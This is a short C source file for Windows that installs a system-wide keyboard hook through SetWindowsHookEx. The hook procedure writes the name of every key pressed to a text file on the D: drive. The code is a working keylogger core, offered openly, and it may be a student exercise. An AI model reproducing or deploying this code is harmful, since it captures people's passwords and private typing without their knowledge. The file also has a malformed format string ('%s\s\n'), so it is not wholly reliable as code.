#include "key.h"
#include <stdio.h>

BOOL installhook()
{
	g_hook=SetWindowsHookEx(WH_KEYBOARD, KEYBOARDPROC, GetModuleHandle(L"key"), 0);
	if (g_hook == NULL)
		return FALSE;
	return TRUE;
}
BOOL uninstallhook()
{
	return UnhookWindowsHookEx(g_hook);
}
LRESULT CALLBACK KEYBOARDPROC(int ncode, WPARAM wParam, LPARAM Lparam)
{
	if (ncode < 0 || ncode == HC_NOREMOVE)
		return CallNextHookEx(g_hook, ncode, wParam, Lparam);
	if (Lparam & 0x40000000)
	{
		return CallNextHookEx(g_hook, ncode, wParam, Lparam);
	}
	char szkeyname[100];
	GetKeyNameTextA(Lparam, szkeyname, 100);
	FILE* fp = fopen("D:\\as.txt", "a");
	if (fp==NULL)
		return CallNextHookEx(g_hook, ncode, wParam, Lparam);
	char szwrite[255];
	sprintf(szwrite, "%s\s\n", szkeyname);
	fwrite(szwrite, 1, strlen(szwrite), fp);
	fclose(fp);
	return CallNextHookEx(g_hook, ncode, wParam, Lparam);
}
